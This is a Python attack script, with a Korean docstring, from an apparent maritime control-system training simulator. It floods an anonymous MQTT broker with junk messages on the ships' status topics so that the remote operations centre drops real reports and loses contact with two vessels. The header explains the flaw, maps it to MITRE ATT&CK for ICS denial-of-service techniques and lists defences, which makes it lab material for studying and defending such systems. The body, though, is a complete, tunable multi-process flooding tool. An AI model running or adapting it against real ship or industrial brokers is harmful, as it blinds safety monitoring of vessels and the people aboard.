"""
통신 교란 — 관제(ROC) 블랙아웃: A·B 중계를 끊어 관제 두절 — PART B(통신 중계 계층) · 찬민
----------------------------------------------------------------------------------------
MITRE ATT&CK for ICS : T0814 (Denial of Service) · T0826 (Loss of Availability)
STRIDE               : Denial of Service

[취약 원리]
  모든 선박–육상 통신이 단 하나의 MQTT 브로커(단일 장애점)에 몰려 있고, 브로커가
  익명 접속·무제한 발행을 허용한다(allow_anonymous true). 공격자가 '여러 프로세스 ×
  여러 연결'로 ROC 구독 경로(ship/+/status)에 대용량 메시지를 쏟아부으면, 브로커의
  ROC 전송 큐(기본 QoS0 max_queued_messages=1000)가 넘쳐 '진짜 선박 보고'까지 함께
  버려진다. → ROC 가 ship_a·ship_b 보고를 10초 이상 못 받는다.

[피해]
  ROC(localhost:8080)는 10초(OFFLINE_SEC) 넘게 보고가 없는 배를 '통신 두절'로 표시하고
  흐리게 처리한다 → A·B 가 관제되지 않는다(감시 상실). 공격을 멈추면 1초 내 복구된다.

[대책]
  브로커 이중화/장애조치, 접속·발행 레이트리밋과 접근통제(ACL), 선박별 전용 채널/QoS 분리.

※ 시뮬레이터(docker shipnet) 안에서만 동작. 반드시 attacker 컨테이너에서 실행한다.
※ attacker/ 스크립트를 바꾼 뒤에는 꼭 이미지 재빌드:  docker compose build attacker

  실행:
    docker compose run --rm attacker python attacker/b_blackout.py
    docker compose run --rm attacker python attacker/b_blackout.py --seconds 25 --procs 10 --conns 4 --size 4096
"""
import os
import time
import argparse
import multiprocessing as mp

import paho.mqtt.client as mqtt
import c_common as cc

# ROC 가 구독하는 바로 그 토픽들 — 진짜 보고와 같은 큐로 들어가 함께 밀려나게 한다.
TOPICS = ["ship/ship_a/status", "ship/ship_b/status"] + [f"ship/flood{i:02d}/status" for i in range(30)]


def worker(idx, seconds, conns, size, counter):
    """한 프로세스: 여러 연결로 ROC 구독 경로에 최대 속도로 대용량 발행."""
    payload = b"x" * size                      # 비-JSON(깨진) 페이로드 → 진짜 배 age는 리셋 안 됨
    clients = []
    for k in range(conns):
        try:
            c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=f"atk-{idx}-{k}-{os.getpid()}")
            c.connect(cc.BROKER_HOST, cc.BROKER_PORT, 60)
            c.loop_start()
            clients.append(c)
        except Exception:
            pass
    if not clients:
        return
    end = time.time() + seconds
    n = 0
    while time.time() < end:
        for c in clients:
            for t in TOPICS:
                c.publish(t, payload, qos=0)
        n += len(clients) * len(TOPICS)
    for c in clients:
        try:
            c.loop_stop(); c.disconnect()
        except Exception:
            pass
    with counter.get_lock():
        counter.value += n


def run(seconds, procs, conns, size):
    print(f"[통신 교란] 브로커 DoS 시작 — 프로세스 {procs} × 연결 {conns} · 페이로드 {size}B · {seconds}s", flush=True)
    print("           ROC(8080) 구독 경로(ship/+/status)를 포화시켜 A·B 보고를 밀어낸다.", flush=True)
    print("           10초 넘게 지속되면 8080에서 ship_a·ship_b가 '통신 두절'로 흐려지며 관제 불가.", flush=True)
    t0 = time.time()
    counter = mp.Value("q", 0)
    ps = [mp.Process(target=worker, args=(i, seconds, conns, size, counter)) for i in range(procs)]
    for p in ps:
        p.start()
    for p in ps:
        p.join()
    total = counter.value
    dt = time.time() - t0
    print(f"[통신 교란] 종료 — 총 {total:,}건 발행 ({total/max(dt,1):,.0f}건/s). "
          f"공격을 멈추면 A·B는 1초 내 다시 나타난다.", flush=True)
    return {"sent": total}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="통신 교란(ROC 블랙아웃 — A·B 중계 끊어 두절)")
    ap.add_argument("--seconds", type=int, default=20, help="교란 지속 시간(초, 12초 이상 권장)")
    ap.add_argument("--procs", type=int, default=max(mp.cpu_count(), 6), help="동시 프로세스 수(기본=CPU 코어 수)")
    ap.add_argument("--conns", type=int, default=4, help="프로세스당 MQTT 연결 수")
    ap.add_argument("--size", type=int, default=4096, help="페이로드 크기(byte) — 클수록 브로커 부하↑")
    a = ap.parse_args()
    if a.seconds < 12:
        print(f"[주의] A·B가 '통신 두절(10초)'로 사라지려면 12초 이상 권장 (현재 {a.seconds}s).", flush=True)
    run(a.seconds, a.procs, a.conns, a.size)
